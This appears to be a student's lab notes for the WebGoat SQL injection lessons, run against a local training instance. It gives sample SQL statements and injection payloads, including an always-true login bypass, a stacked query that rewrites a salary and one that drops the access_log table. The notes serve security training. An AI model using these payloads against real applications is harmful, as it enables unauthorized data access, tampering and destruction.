# Lab Steps & Answers — SQL Injection (A1 lessons 1–13)

**Reference:** Lessons A1_ Injection -> SQL injection (intro) — complete lessons 1 to 13.

## Step 1: Access
URL used in lab:
```
http://127.0.0.1:8080/WebGoat/start.mvc#lesson/SqlInjection.lesson
```

## Sample SQL queries referenced in the project doc:
- Retrieve department of Bob Franco:
```sql
SELECT department FROM Employees WHERE first_name = 'Bob' AND last_name = 'Franco';
```

- Change department of Tobi Barnett to 'Sales':
```sql
UPDATE Employees SET department='Sales' WHERE first_name='Tobi' AND last_name='Barnett';
```

- Add column "phone" to employees:
```sql
ALTER TABLE employees ADD phone varchar(20);
```

- Grant rights on table to user unauthorized_user:
```sql
GRANT ALL PRIVILEGES ON grant_rights TO unauthorized_user;
```

## Common lesson tasks and recommended approach:
1. Read the lesson description carefully.
2. Try simple payloads like: `' OR '1'='1' --`
3. Observe the application's response and any error messages.
4. Progressively escalate to UNION queries, time-based payloads, and stacked queries (if DB supports them).

## Example exploitation scenarios from lessons:
- Retrieve all users:
  Use input: `' OR '1'='1' --`
- SQL query chaining (update own salary):
  Example payload:
  ```
  ' OR 1=1; UPDATE Employees SET Salary = 900000 WHERE first_name = 'John' --
  ```
  Note: Some DBs prevent multiple statements.

- Delete access_log table:
  ```
  ' ; DROP TABLE access_log; --
  ```

## Safety & Notes:
- Some payloads may not execute depending on DB and WebGoat configuration.
- Document each step with screenshots in `assets/`.
